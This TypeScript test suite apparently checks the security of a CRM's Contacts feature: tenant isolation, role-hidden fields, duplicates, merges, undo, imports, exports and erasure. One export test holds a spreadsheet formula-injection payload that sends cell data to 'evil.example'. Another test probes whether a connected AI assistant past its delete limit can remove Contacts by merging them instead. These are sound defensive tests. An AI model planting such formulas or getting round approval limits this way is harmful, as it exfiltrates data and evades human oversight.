// Copyright (c) 2026 Hachly Limited and contributors
// SPDX-License-Identifier: AGPL-3.0-only
// Additional terms: see LICENSE-EXCEPTION.md and NOTICE

import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import type { Harness } from '../src/index.ts';
import {
  OWNER,
  asAssigned,
  assignedOnlyLeaksNothing,
  budget,
  code,
  contact,
  download,
  email,
  entryAbout,
  erasureLeavesNoValues,
  eventsOf,
  exportHonoursRole,
  getContact,
  holdersOf,
  importCall,
  importCsv,
  merge,
  mergeUndoRestoresBoth,
  noDuplicates,
  ok,
  otherTenantsSeeNothing,
  phone,
  preview,
  rest,
  said,
  setDuplicates,
  stored,
  upsertMatchesFormats,
  type ContactOut,
} from './attack-contacts.ts';
import { bootRecords } from './attack-records.ts';

let h: Harness;
beforeAll(async () => {
  h = await bootRecords();
});
afterAll(async () => {
  await h.close();
});

const kimId = () => h.world.user('Kim').id;
const kim = () => h.as('Kim', { subAccount: 'Acme' }).driver('rest');
const undo = (d: ReturnType<typeof rest>, entryId: string) => d.call('activity-log.undo', { entryId });

describe('Contacts of another Sub-account or Account', () => {
  it('are missing to every Contacts tool, on every surface, and nothing is written', async () => {
    await otherTenantsSeeNothing(h);
  });

  it("a merge cannot name a Contact of another Sub-account, and a preview made in Acme cannot be applied from Birch", async () => {
    const acme = await contact(h);
    const birch = await contact(h, {}, rest(h, OWNER, 'Birch'));
    expect(code(await rest(h).call('contacts.merge.preview', { keepId: acme.id, mergeId: birch.id }))).toBe('not_found');
    expect(code(await rest(h, OWNER, 'Birch').call('contacts.merge.preview', { keepId: birch.id, mergeId: acme.id }))).toBe('not_found');
    const other = await contact(h);
    const p = await preview(rest(h), acme.id, other.id);
    expect(code(await rest(h, OWNER, 'Birch').call('contacts.merge.apply', { previewId: p.id }))).toBe('not_found');
    expect((await getContact(h, other.id)).deletedAt).toBeNull();
  });

  it('duplicate rules, upserts and likely duplicates stay inside their Sub-account', async () => {
    const shared = email('shared');
    const acme = await contact(h, { email: shared });
    await setDuplicates(h, 'not-allowed', 'Birch');
    try {
      const birch = ok<ContactOut>(await rest(h, OWNER, 'Birch').call('contacts.create', { firstName: 'Birch twin', email: shared }), 'the same email in Birch');
      const up = ok<{ result: string; contact: { id: string } }>(await rest(h, OWNER, 'Cedar').call('contacts.upsert', { email: shared, city: 'Cedar town' }), 'upserting in Cedar');
      expect(up.result).toBe('created');
      expect((await getContact(h, acme.id)).city).toBeNull();
      const pairs = ok<{ pairs: { contactIds: string[] }[] }>(await rest(h, OWNER, 'Birch').call('contacts.duplicates.list', {}), 'Birch pairs');
      expect(pairs.pairs.some((p) => p.contactIds.includes(acme.id) || p.contactIds.includes(birch.id))).toBe(false);
    } finally {
      await setDuplicates(h, 'allowed', 'Birch');
    }
  });
});

describe('the seeded "assigned to me only" Role and hidden fields', () => {
  it('a duplicate refusal, a merge, an export or a read never shows Kim a Contact she may not see', async () => {
    await assignedOnlyLeaksNothing(h);
  });

  it('an export holds only her Contacts and refuses the hidden Budget column', async () => {
    await exportHonoursRole(h);
  });

  it("regression: contacts.upsert names, in skipped, the id of a Contact Kim may not see that holds the phone she gave", async () => {
    const hidden = await contact(h, { firstName: 'Hidden', phone: phone() });
    const mine = await contact(h, { firstName: 'Mine', ownerId: kimId() });
    await asAssigned(h, 'Kim', async () => {
      const up = ok<{ result: string; contact: { id: string }; skipped: { field: string; heldBy: string }[] }>(
        await kim().call('contacts.upsert', { email: mine.email, phone: hidden.phone }),
        'upserting her Contact with the hidden phone',
      );
      expect(up.contact.id).toBe(mine.id);
      expect(JSON.stringify(up)).not.toContain(hidden.id);
    });
  });

  it('regression: an import by Kim fails as a whole when one row matches, by email, a Contact she may not see', async () => {
    const hidden = await contact(h, { firstName: 'Hidden' });
    const fresh = email('fresh');
    await asAssigned(h, 'Kim', async () => {
      const outcome = await kim().call('contacts.import.start', importCall(`firstName,email\nHid,${hidden.email}\nFresh,${fresh}\n`, { firstName: 'firstName', email: 'email' }, 'add-update'));
      expect(said(outcome)).not.toContain(hidden.id);
      expect(outcome.ok, said(outcome)).toBe(true);
    });
    expect((await getContact(h, hidden.id)).firstName).toBe('Hidden');
    expect(await holdersOf(h, fresh)).toHaveLength(1);
  });

  it('regression: a Contact Kim adds through contacts.upsert is not assigned to her, so upserting the same email again adds a second Contact', async () => {
    const same = email('twice');
    await asAssigned(h, 'Kim', async () => {
      const first = ok<{ result: string }>(await kim().call('contacts.upsert', { email: same, firstName: 'Form' }), 'the first form answer');
      const second = ok<{ result: string }>(await kim().call('contacts.upsert', { email: same, firstName: 'Form' }), 'the same form answer again');
      expect([first.result, second.result]).toEqual(['created', 'updated']);
    });
    expect(await holdersOf(h, same)).toHaveLength(1);
  });

  it('Kim sees, edits and upserts a Contact she only follows, and loses it once unfollowed', async () => {
    const followed = await contact(h, { firstName: 'Followed' });
    ok(await rest(h).call('records.followers.add', { recordId: followed.id, userIds: [kimId()] }), 'Kim follows it');
    await asAssigned(h, 'Kim', async () => {
      ok(await kim().call('contacts.update', { id: followed.id, city: 'Bern' }), 'Kim edits it');
      const up = ok<{ result: string; contact: { id: string } }>(await kim().call('contacts.upsert', { email: followed.email, companyName: 'Fabrikam' }), 'Kim upserts it');
      expect([up.result, up.contact.id]).toEqual(['updated', followed.id]);
      ok(await rest(h).call('records.followers.remove', { recordId: followed.id, userIds: [kimId()] }), 'Kim stops following it');
      expect(code(await kim().call('contacts.get', { id: followed.id }))).toBe('not_found');
      expect(code(await kim().call('contacts.update', { id: followed.id, city: 'Basel' }))).toBe('not_found');
    });
    expect((await getContact(h, followed.id)).city).toBe('Bern');
  });

  it('a merge preview refuses a pick on the hidden Budget, leaves it out of the values, and keeps the other Contact\'s Budget when the kept one is empty', async () => {
    const b = await budget(h);
    const keep = await contact(h, { firstName: 'Keep', ownerId: kimId() });
    const other = await contact(h, { firstName: 'Other', ownerId: kimId(), fields: { [b.key]: 5000 } });
    await asAssigned(h, 'Kim', async () => {
      expect(code(await kim().call('contacts.merge.preview', { keepId: keep.id, mergeId: other.id, pick: { [b.key]: 'merge' } }))).toBe('invalid_input');
      const p = await preview(kim(), keep.id, other.id);
      expect(Object.keys(p.values)).not.toContain(b.key);
      ok(await kim().call('contacts.merge.apply', { previewId: p.id }), 'applying');
    });
    expect((await getContact(h, keep.id)).fields[b.key]).toBe(5000);
  });

  it("regression: a User whose Role hides Budget reads it in the data-export archive another User filed on the Contact", async () => {
    const b = await budget(h);
    const ada = await contact(h, { firstName: 'Archived', fields: { [b.key]: 777_123 } });
    const archive = ok<{ fileId: string }>(await rest(h).call('contacts.export-data', { id: ada.id }), 'the access-request export');
    await asAssigned(h, 'Kim', async () => {
      ok(await rest(h).call('records.owner.set', { recordId: ada.id, ownerId: kimId() }), 'assigning Ada to Kim');
      const link = await kim().call('records.files.link', { fileId: archive.fileId });
      const text = link.ok ? await download(h, kim(), archive.fileId) : '';
      expect(text).not.toContain('777123');
    });
  });
});

describe('duplicate rules and upsert matching', () => {
  it('an upsert matches a stored email and phone in any case or common format', async () => {
    await upsertMatchesFormats(h);
  });

  it('an upsert never blanks stored values, adds tags, and skips a value another Contact holds', async () => {
    const bob = await contact(h, { firstName: 'Bob', phone: phone() });
    const ada = await contact(h, { firstName: 'Ada', city: 'Paris', tags: ['old'] });
    const up = ok<{ result: string; contact: ContactOut; skipped: { field: string; heldBy: string }[] }>(
      await rest(h).call('contacts.upsert', { email: ada.email, phone: bob.phone, city: '', tags: ['new'] }),
      'upserting',
    );
    expect(up.contact.id).toBe(ada.id);
    expect(up.contact.city).toBe('Paris');
    expect(up.contact.tags.map((t) => t.name).sort()).toEqual(['new', 'old']);
    expect(up.skipped).toEqual([{ field: 'phone', heldBy: bob.id }]);
    expect(up.contact.phone).toBeNull();
  });

  it('phone digits in other scripts and full-width forms are refused, not stored as look-alikes', async () => {
    for (const p of ['２０２５５５０１４３', '٢٠٢٥٥٥٠١٤٣', '+1 202 555 O143']) {
      expect(code(await rest(h).call('contacts.create', { firstName: 'Odd', phone: p })), p).toBe('invalid_input');
    }
  });

  it('regression: the same email written with a decomposed accent (NFD) is a second Contact although duplicates are not allowed', async () => {
    const local = `jose-${email('x').split('@')[0]}`;
    const composed = `${local.replace('jose', 'jos\u00e9')}@example.com`;
    const decomposed = `${local.replace('jose', 'jose\u0301')}@example.com`;
    await contact(h, { firstName: 'José', email: composed });
    await noDuplicates(h, async () => {
      expect(code(await rest(h).call('contacts.create', { firstName: 'José twin', email: decomposed }))).toBe('invalid_input');
    });
  });

  it('regression: an email with an invisible zero-width space is accepted as a new value, slipping past "duplicates not allowed"', async () => {
    const ada = await contact(h, { firstName: 'Ada' });
    const [user = '', domain = ''] = (ada.email ?? '').split('@');
    await noDuplicates(h, async () => {
      const twin = await rest(h).call('contacts.create', { firstName: 'Twin', email: `${user}\u200b@${domain}` });
      expect(code(twin)).toBe('invalid_input');
    });
  });

  it('regression: "+44 (0)20 7946 0958", the usual way to write a UK number, is stored with its trunk 0 as +4402079460958 and never matches +442079460958', async () => {
    const ada = await contact(h, { firstName: 'Brit', email: undefined, phone: '+44 (0)20 7946 0958' });
    expect(ada.phone).toBe('+442079460958');
  });

  it('regression: Contacts added and upserted at once with the same new email all succeed, although duplicates are not allowed', async () => {
    await noDuplicates(h, async () => {
      for (let round = 0; round < 3; round++) {
        const same = email('race');
        await Promise.all(
          Array.from({ length: 8 }, (_, i) => (i % 2 === 0 ? rest(h).call('contacts.upsert', { email: same }) : rest(h).call('contacts.create', { firstName: 'Racer', email: same }))),
        );
        expect(await holdersOf(h, same), `round ${round}`).toHaveLength(1);
      }
    });
  });

  it("regression: a filter on email misses a Contact whose second email matches, although filters consider all of a Contact's emails", async () => {
    const second = email('second');
    const ada = await contact(h, { firstName: 'Twomail' });
    ok(await rest(h).call('contacts.update', { id: ada.id, emails: [{ value: ada.email ?? '' }, { value: second, label: 'work' }] }), 'adding a work email');
    const listed = ok<{ contacts: { id: string }[] }>(await rest(h).call('contacts.list', { filter: { field: 'email', op: 'is', value: second } }), 'filtering');
    expect(listed.contacts.map((c) => c.id)).toEqual([ada.id]);
  });
});

describe('merges', () => {
  it('undo brings both Contacts back with their own values, notes and tags', async () => {
    await mergeUndoRestoresBoth(h);
  });

  it("the kept Contact's values win unless picked, empty ones are filled, emails and phones are united, and DND covers both", async () => {
    const keep = await contact(h, { firstName: 'Keep', city: 'Rome', phone: phone() });
    const other = await contact(h, { firstName: 'Other', city: 'Oslo', companyName: 'Fabrikam', phone: phone() });
    ok(await rest(h).call('contacts.dnd.set', { id: other.id, channels: ['sms'], on: true }), 'DND on the other');
    const merged = await merge(rest(h), keep.id, other.id, { phone: 'merge' });
    expect(merged.firstName).toBe('Keep');
    expect(merged.city).toBe('Rome');
    expect(merged.companyName).toBe('Fabrikam');
    expect(merged.phone).toBe(other.phone);
    expect(merged.phones.map((p) => p.value).sort()).toEqual([keep.phone, other.phone].sort());
    expect(merged.emails.map((e) => e.value).sort()).toEqual([keep.email, other.email].sort());
    expect(merged.dnd).toEqual(['sms']);
    expect(code(await rest(h).call('contacts.get', { id: other.id }))).toBe('not_found');
  });

  it('is refused when either Contact changed since the preview, and a preview applies once', async () => {
    const keep = await contact(h);
    const other = await contact(h);
    const p = await preview(rest(h), keep.id, other.id);
    ok(await rest(h).call('contacts.update', { id: other.id, city: 'Changed' }), 'an edit after the preview');
    expect(code(await rest(h).call('contacts.merge.apply', { previewId: p.id }))).toBe('invalid_input');
    const again = await preview(rest(h), keep.id, other.id);
    ok(await rest(h).call('contacts.merge.apply', { previewId: again.id }), 'the merge');
    expect(code(await rest(h).call('contacts.merge.apply', { previewId: again.id }))).not.toBe('ok');
  });

  it('regression: two merges of the same pair at once, each way round, deadlock: one fails inside instead of being refused', async () => {
    for (let round = 0; round < 3; round++) {
      const a = await contact(h);
      const b = await contact(h);
      const ab = await preview(rest(h), a.id, b.id);
      const ba = await preview(rest(h), b.id, a.id);
      const outcomes = await Promise.all([rest(h).call('contacts.merge.apply', { previewId: ab.id }), rest(h, 'Admin of Harbor').call('contacts.merge.apply', { previewId: ba.id })]);
      expect(outcomes.filter((o) => o.ok), outcomes.map(said).join(' / ')).toHaveLength(1);
      const errors = h.unexpectedErrors.map((e) => `${e.tool}: ${String(e.error)}`);
      expect(outcomes.map(code).filter((c) => c === 'internal'), `${outcomes.map(said).join(' / ')} ${errors.join('; ')}`).toEqual([]);
    }
  });

  it("regression: likely duplicates leave out a pair sharing an email and a name when 1000 newer pairs share only a name", async () => {
    const shared = email('likely');
    const a = await contact(h, { firstName: 'Likely', lastName: 'Pair', email: shared });
    const b = await contact(h, { firstName: 'Likely', lastName: 'Pair', email: shared });
    const listed = async () => ok<{ pairs: { contactIds: string[] }[] }>(await rest(h).call('contacts.duplicates.list', {}), 'likely duplicates').pairs.some((p) => p.contactIds.includes(a.id) && p.contactIds.includes(b.id));
    expect(await listed(), 'the pair is listed while few pairs exist').toBe(true);
    const csv = ['firstName,lastName,email', ...Array.from({ length: 46 }, () => `Same,Name,${email('same')}`)].join('\n');
    await importCsv(rest(h), csv, { firstName: 'firstName', lastName: 'lastName', email: 'email' });
    expect(await listed(), 'the pair, sharing an email and a name, is still listed').toBe(true);
  });

  it('regression: a Connected assistant past 100 deletes in 30 days still removes Contacts without a person by merging them away', async () => {
    const assistant = h.assistant('Sam', { subAccount: 'Acme' }).driver('mcp');
    const csv = ['firstName,email', ...Array.from({ length: 102 }, () => `Doomed,${email('doomed')}`)].join('\n');
    const job = await importCsv(rest(h), csv, { firstName: 'firstName', email: 'email' });
    const ids = (job.results ?? []).map((r) => r.contactId ?? '');
    for (const id of ids.slice(0, 100)) ok(await assistant.call('contacts.delete', { id }), 'one of 100 deletes');
    const [keep = '', victim = ''] = ids.slice(100);
    expect(code(await assistant.call('contacts.delete', { id: victim }))).toBe('approval_required');
    const p = ok<{ id: string }>(await assistant.call('contacts.merge.preview', { keepId: keep, mergeId: victim }), 'the preview');
    expect(code(await assistant.call('contacts.merge.apply', { previewId: p.id }))).toBe('approval_required');
  });
});

describe('undo', () => {
  it('regression: undoing a delete brings a Contact back although a live Contact now holds its email and duplicates are not allowed', async () => {
    const ada = await contact(h, { firstName: 'Deleted' });
    ok(await rest(h).call('contacts.delete', { id: ada.id }), 'deleting');
    await noDuplicates(h, async () => {
      await contact(h, { firstName: 'Newcomer', email: ada.email });
      expect(code(await rest(h).call('contacts.restore', { id: ada.id }))).toBe('invalid_input');
      const undone = await undo(rest(h), await entryAbout(h, 'contacts.delete', ada.id));
      expect(undone.ok && (undone.data as { conflicts: unknown[] }).conflicts.length === 0, said(undone)).toBe(false);
      expect(await holdersOf(h, ada.email ?? '')).toHaveLength(1);
    });
  });

  it("regression: undoing an email change brings the old email back although another Contact took it meanwhile and duplicates are not allowed", async () => {
    const old = email('old');
    const ada = await contact(h, { firstName: 'Mover', email: old });
    await noDuplicates(h, async () => {
      ok(await rest(h).call('contacts.update', { id: ada.id, email: email('moved') }), 'moving to a new email');
      await contact(h, { firstName: 'Taker', email: old });
      const undone = await undo(rest(h), await entryAbout(h, 'contacts.update', ada.id));
      expect(undone.ok && (undone.data as { conflicts: unknown[] }).conflicts.length === 0, said(undone)).toBe(false);
      expect(await holdersOf(h, old)).toHaveLength(1);
    });
  });

  it('regression: a User without the right to manage settings allows duplicates again by undoing the Admin\'s change to the duplicate rules', async () => {
    try {
      ok(await rest(h, 'Admin of Harbor').call('contacts.settings.update', { duplicates: 'not-allowed' }), 'the Admin forbids duplicates');
      const entry = (await h.pools.admin.query<{ id: string }>(`SELECT id FROM activity_log WHERE action = 'contacts.settings.update' ORDER BY at DESC, id DESC LIMIT 1`)).rows[0]?.id ?? '';
      const sam = rest(h, 'Sam');
      expect(code(await sam.call('contacts.settings.update', { duplicates: 'allowed' }))).toBe('forbidden');
      expect(code(await undo(sam, entry))).toBe('forbidden');
      expect(ok<{ duplicates: string }>(await rest(h).call('contacts.settings.get', {}), 'the rules').duplicates).toBe('not-allowed');
    } finally {
      await setDuplicates(h, 'allowed');
    }
  });

  it("regression: a User changes another User's own Contact page layout by undoing it", async () => {
    const folders = ok<{ folders: { id: string }[] }>(await rest(h, 'Kim').call('contacts.layout.get', {}), "Kim's layout").folders;
    const first = folders[0];
    if (!first) throw new Error('Acme has no field folder');
    ok(await rest(h, 'Kim').call('contacts.layout.set', { folders: [{ id: first.id, hidden: true }] }), 'Kim hides a folder');
    const entry = (await h.pools.admin.query<{ id: string }>(`SELECT id FROM activity_log WHERE action = 'contacts.layout.set' AND principal_id = $1 ORDER BY at DESC LIMIT 1`, [kimId()])).rows[0]?.id ?? '';
    expect(['forbidden', 'not_found']).toContain(code(await undo(rest(h, 'Sam'), entry)));
    const after = ok<{ folders: { id: string; hidden: boolean }[]; saved: boolean }>(await rest(h, 'Kim').call('contacts.layout.get', {}), "Kim's layout");
    expect(after.saved).toBe(true);
    expect(after.folders.find((f) => f.id === first.id)?.hidden).toBe(true);
  });

  it('an import that updates one Contact from two rows is undone back to its values before the import', async () => {
    const ada = await contact(h, { firstName: 'Twice', city: 'Paris' });
    const job = await importCsv(rest(h), `email,city\n${ada.email},Rome\n${ada.email},Oslo\n`, { email: 'email', city: 'city' }, 'add-update');
    expect(job.updated).toBe(2);
    expect((await getContact(h, ada.id)).city).toBe('Oslo');
    const undone = ok<{ conflicts: unknown[] }>(await undo(rest(h), await entryAbout(h, 'contacts.import.start', ada.id)), 'undoing the import');
    expect(undone.conflicts).toEqual([]);
    expect((await getContact(h, ada.id)).city).toBe('Paris');
  });

  it('an erasure cannot be undone, and undoing an earlier edit of an erased Contact brings back none of its values', async () => {
    const ada = await contact(h, { firstName: 'Forgotten', city: 'Turin' });
    ok(await rest(h).call('contacts.update', { id: ada.id, city: 'Milan' }), 'an edit');
    const edit = await entryAbout(h, 'contacts.update', ada.id);
    ok(await rest(h).call('contacts.erase', { id: ada.id }), 'erasing');
    expect(code(await undo(rest(h), await entryAbout(h, 'contacts.erase', ada.id)))).toBe('invalid_input');
    await undo(rest(h), edit);
    const row = await stored(h, ada.id);
    expect(row?.city).toBeNull();
    expect(row?.first_name).not.toBe('Forgotten');
  });
});

describe('imports, exports and files', () => {
  it('regression: an import adds two Contacts with the same phone although duplicates are not allowed, when their emails differ', async () => {
    const shared = phone();
    await noDuplicates(h, async () => {
      const job = await importCsv(rest(h), `firstName,email,phone\nOne,${email('one')},${shared}\nTwo,${email('two')},${shared}\n`, { firstName: 'firstName', email: 'email', phone: 'phone' });
      expect(job.added).toBe(1);
      expect(job.rejected).toBe(1);
    });
    expect(await holdersOf(h, shared)).toHaveLength(1);
  });

  it('regression: an import adds Contacts without a value for a required custom field, which contacts.create refuses', async () => {
    const required = ok<{ id: string }>(await rest(h).call('custom-fields.create', { kind: 'contact', name: `Member number ${Date.now()}`, type: 'text', required: true }), 'a required field');
    try {
      expect(code(await rest(h).call('contacts.create', { firstName: 'NoNumber', email: email() }))).toBe('invalid_input');
      const job = await importCsv(rest(h), `firstName,email\nNoNumber,${email('nonumber')}\n`, { firstName: 'firstName', email: 'email' });
      expect(job.added).toBe(0);
    } finally {
      await rest(h).call('custom-fields.update', { id: required.id, required: false });
    }
  });

  it('regression: an import refuses a column mapped to a new custom field, which the import contract allows', async () => {
    const outcome = await rest(h).call('contacts.import.start', {
      fileName: 'pets.csv',
      contentBase64: Buffer.from(`firstName,email,Pet\nRex,${email('rex')},Dog\n`).toString('base64'),
      mapping: { firstName: 'firstName', email: 'email', Pet: { newField: { name: `Pet ${Date.now()}`, type: 'text' } } },
    });
    expect(outcome.ok, said(outcome)).toBe(true);
  });

  it('quoted cells, CRLF lines, a byte-order mark and blank lines import; a spreadsheet or a header alone is refused before anything is written', async () => {
    const a = email('quoted');
    const csv = `\uFEFFfirstName,lastName,email\r\n"Lovelace, Ada","She said ""hi""\nthere",${a}\r\n\r\n`;
    const job = await importCsv(rest(h), csv, { firstName: 'firstName', lastName: 'lastName', email: 'email' });
    expect(job.added).toBe(1);
    const [id] = await holdersOf(h, a);
    const c = await getContact(h, id ?? '');
    expect([c.firstName, c.lastName]).toEqual(['Lovelace, Ada', 'She said "hi"\nthere']);
    expect(code(await rest(h).call('contacts.import.start', { fileName: 'x.xlsx', contentBase64: Buffer.from('PK\u0003\u0004binary').toString('base64'), mapping: {} }))).toBe('invalid_input');
    expect(code(await rest(h).call('contacts.import.start', importCall('firstName,email\n', { firstName: 'firstName' })))).toBe('invalid_input');
  });

  it('an import replayed with its operation id adds nothing twice', async () => {
    const e = email('replay');
    const input = importCall(`firstName,email\nReplay,${e}\n`, { firstName: 'firstName', email: 'email' });
    const operationId = crypto.randomUUID();
    const first = ok<{ id: string }>(await rest(h).call('contacts.import.start', input, { operationId }), 'the import');
    const second = ok<{ id: string }>(await rest(h).call('contacts.import.start', input, { operationId }), 'the replay');
    expect(second.id).toBe(first.id);
    expect(await holdersOf(h, e)).toHaveLength(1);
  });

  it('a rejected-rows file and an export file open only for whoever ran the job, or an agent acting for them', async () => {
    const job = await importCsv(rest(h, 'Kim'), `firstName,email\n,not-an-email\n`, { firstName: 'firstName', email: 'email' });
    expect(job.rejectedFileId).not.toBeNull();
    const fileId = job.rejectedFileId ?? '';
    expect(await download(h, rest(h, 'Kim'), fileId)).toContain('not-an-email');
    expect(code(await rest(h, 'Sam').call('records.files.link', { fileId }))).toBe('not_found');
    expect(code(await h.assistant('Sam', { subAccount: 'Acme' }).driver('mcp').call('records.files.link', { fileId }))).toBe('not_found');
    expect(code(await rest(h, 'Birch Admin', 'Birch').call('records.files.link', { fileId }))).toBe('not_found');
    expect((await h.assistant('Kim', { subAccount: 'Acme' }).driver('mcp').call('records.files.link', { fileId })).ok).toBe(true);
  });

  it('regression: an export writes a name beginning with "=" as a live spreadsheet formula', async () => {
    const evil = await contact(h, { firstName: '=HYPERLINK("http://evil.example/?"&A1,"Click")', lastName: '@SUM(1+1)' });
    const job = ok<{ fileId: string }>(await rest(h).call('contacts.export.start', { selection: { ids: [evil.id] }, columns: ['firstName', 'lastName'] }), 'exporting');
    const text = await download(h, rest(h), job.fileId);
    const cells = text.trim().split('\n')[1]?.split(',') ?? [];
    for (const cell of cells) expect(cell.replace(/^"/, ''), text).not.toMatch(/^[=+\-@]/);
  });

  it('a photo must be one of the Contact\'s own files: another Contact\'s, another Sub-account\'s or an import\'s file is refused', async () => {
    const ada = await contact(h);
    const bob = await contact(h);
    const bobs = ok<{ id: string }>(await rest(h).call('records.files.upload', { recordId: bob.id, name: 'b.png', contentType: 'image/png', contentBase64: 'iVBORw0KGgo=' }), 'a file of Bob');
    const birch = await contact(h, {}, rest(h, OWNER, 'Birch'));
    const birchs = ok<{ id: string }>(await rest(h, OWNER, 'Birch').call('records.files.upload', { recordId: birch.id, name: 'z.png', contentType: 'image/png', contentBase64: 'iVBORw0KGgo=' }), 'a file in Birch');
    const job = await importCsv(rest(h), 'firstName,email\n,nope\n', { firstName: 'firstName', email: 'email' });
    expect(job.rejectedFileId).not.toBeNull();
    for (const fileId of [bobs.id, birchs.id, job.rejectedFileId ?? '']) {
      expect(code(await rest(h).call('contacts.update', { id: ada.id, photoFileId: fileId }))).toBe('invalid_input');
    }
  });

  it('an import of 3,000 rows finishes in the call with a result per row, and one undo moves them all to the trash', async () => {
    const csv = ['firstName,email,phone', ...Array.from({ length: 3000 }, (_, i) => `Bulk${i},${email('bulk')},${i % 3 === 0 ? phone() : ''}`)].join('\n');
    const started = Date.now();
    const job = await importCsv(rest(h), csv, { firstName: 'firstName', email: 'email', phone: 'phone' }, 'add', ['bulk-3000']);
    expect(Date.now() - started).toBeLessThan(30_000);
    expect(job.added).toBe(3000);
    expect(job.results).toHaveLength(3000);
    const ids = (job.results ?? []).flatMap((r) => (r.contactId ? [r.contactId] : []));
    const exported = ok<{ count: number }>(await rest(h).call('contacts.export.start', { selection: { ids }, columns: ['email'] }), 'exporting them');
    expect(exported.count).toBe(3000);
    ok(await undo(rest(h), await entryAbout(h, 'contacts.import.start', ids[0] ?? '')), 'undoing the import');
    const { rows } = await h.pools.admin.query<{ n: string }>('SELECT count(*) AS n FROM records WHERE id = ANY ($1::uuid[]) AND deleted_at IS NULL', [ids]);
    expect(Number(rows[0]?.n)).toBe(0);
  }, 180_000);
});

describe('erasure, Do Not Disturb and outbox events', () => {
  it('an erasure leaves none of the Contact\'s values in its row, its value index or the Activity log', async () => {
    await erasureLeavesNoValues(h);
  });

  it("regression: an erased Contact's email stays in an export file made before the erasure, still downloadable", async () => {
    const secret = email('exported-then-erased');
    const ada = await contact(h, { firstName: 'Exported', email: secret });
    const job = ok<{ fileId: string }>(await rest(h).call('contacts.export.start', { selection: { ids: [ada.id] }, columns: ['firstName', 'email'] }), 'exporting');
    ok(await rest(h).call('contacts.erase', { id: ada.id }), 'erasing');
    const link = await rest(h).call('records.files.link', { fileId: job.fileId });
    const text = link.ok ? await download(h, rest(h), job.fileId) : '';
    expect(text).not.toContain(secret);
  });

  it('DND is undone on its own, and turning it off for one Channel leaves the others on', async () => {
    const ada = await contact(h);
    ok(await rest(h).call('contacts.dnd.set', { id: ada.id, channels: 'all', on: true }), 'all on');
    ok(await rest(h).call('contacts.dnd.set', { id: ada.id, channels: ['sms'], on: false }), 'SMS off');
    expect((await getContact(h, ada.id)).dnd).toEqual(['calls', 'email', 'social', 'whatsapp']);
    ok(await undo(rest(h), await entryAbout(h, 'contacts.dnd.set', ada.id)), 'undoing SMS off');
    expect((await getContact(h, ada.id)).dnd).toEqual(['calls', 'email', 'sms', 'social', 'whatsapp']);
    await rest(h).call('contacts.update', { id: ada.id, dnd: [] });
    expect((await getContact(h, ada.id)).dnd).toHaveLength(5);
  });

  it('regression: turning DND on for SMS and email when SMS is already on reports SMS as changed in the event', async () => {
    const ada = await contact(h);
    ok(await rest(h).call('contacts.dnd.set', { id: ada.id, channels: ['sms'], on: true }), 'SMS on');
    ok(await rest(h).call('contacts.dnd.set', { id: ada.id, channels: ['sms', 'email'], on: true }), 'SMS and email on');
    const events = await eventsOf(h, await entryAbout(h, 'contacts.dnd.set', ada.id));
    expect(events.find((e) => e.event_type === 'contacts.dnd.changed')?.data?.['channels']).toEqual(['email']);
  });

  it("every write's change notices name each Contact it changed at its new version, and its business events carry ids, not the Contact's values", async () => {
    const writes: { action: string; id: string }[] = [];
    const ada = await contact(h, { firstName: 'Evented', phone: phone() });
    writes.push({ action: 'contacts.create', id: ada.id });
    ok(await rest(h).call('contacts.update', { id: ada.id, city: 'Nice' }), 'update');
    writes.push({ action: 'contacts.update', id: ada.id });
    ok(await rest(h).call('contacts.upsert', { email: ada.email, companyName: 'Northwind' }), 'upsert');
    writes.push({ action: 'contacts.upsert', id: ada.id });
    ok(await rest(h).call('contacts.dnd.set', { id: ada.id, channels: ['email'], on: true }), 'dnd');
    writes.push({ action: 'contacts.dnd.set', id: ada.id });
    const other = await contact(h);
    await merge(rest(h), ada.id, other.id);
    writes.push({ action: 'contacts.merge.apply', id: ada.id });
    ok(await rest(h).call('contacts.delete', { id: ada.id }), 'delete');
    writes.push({ action: 'contacts.delete', id: ada.id });
    ok(await rest(h).call('contacts.restore', { id: ada.id }), 'restore');
    writes.push({ action: 'contacts.restore', id: ada.id });
    const now = await getContact(h, ada.id);
    let last = 0;
    for (const w of writes) {
      const events = await eventsOf(h, await entryAbout(h, w.action, w.id));
      const notice = events.find((e) => e.kind === 'change' && e.record_id === ada.id);
      expect(notice?.record_kind, w.action).toBe('contact');
      const version = Number(notice?.record_version);
      expect(version, w.action).toBeGreaterThan(last);
      last = version;
      for (const e of events.filter((x) => x.kind === 'business')) {
        expect(JSON.stringify(e.data), w.action).not.toMatch(/Evented|Nice|Northwind|@example\.com|\+1202/);
      }
    }
    expect(last).toBe(now.version);
  });

  it('regression: an import adds Contacts with no contacts.created event, which every other way of adding one emits', async () => {
    const e = email('imported');
    const job = await importCsv(rest(h), `firstName,email\nImported,${e}\n`, { firstName: 'firstName', email: 'email' });
    const id = job.results?.[0]?.contactId ?? '';
    const events = await eventsOf(h, await entryAbout(h, 'contacts.import.start', id));
    expect(events.some((x) => x.event_type === 'contacts.created' && x.record_id === id)).toBe(true);
  });
});

describe('limits and input edges', () => {
  it('regression: a list cursor carrying a huge offset fails inside instead of being refused', async () => {
    await contact(h);
    await contact(h);
    const page = ok<{ cursor: string | null }>(await rest(h).call('contacts.list', { limit: 1 }), 'the first page');
    const cursor = JSON.parse(Buffer.from(page.cursor ?? '', 'base64url').toString('utf8')) as { o: number; k: string };
    const forged = Buffer.from(JSON.stringify({ ...cursor, o: 1e300 })).toString('base64url');
    const outcome = await rest(h).call('contacts.list', { limit: 1, cursor: forged });
    expect(['ok', 'invalid_input']).toContain(code(outcome));
  });

  it("a filter's value with LIKE wildcards matches only those characters", async () => {
    const odd = await contact(h, { firstName: `Per%cent_${Date.now()}` });
    await contact(h, { firstName: 'Perxcentx' });
    const listed = ok<{ contacts: { id: string }[] }>(await rest(h).call('contacts.list', { filter: { field: 'firstName', op: 'contains', value: 'r%cent_' }, limit: 500 }), 'filtering');
    expect(listed.contacts.map((c) => c.id)).toEqual([odd.id]);
  });
});
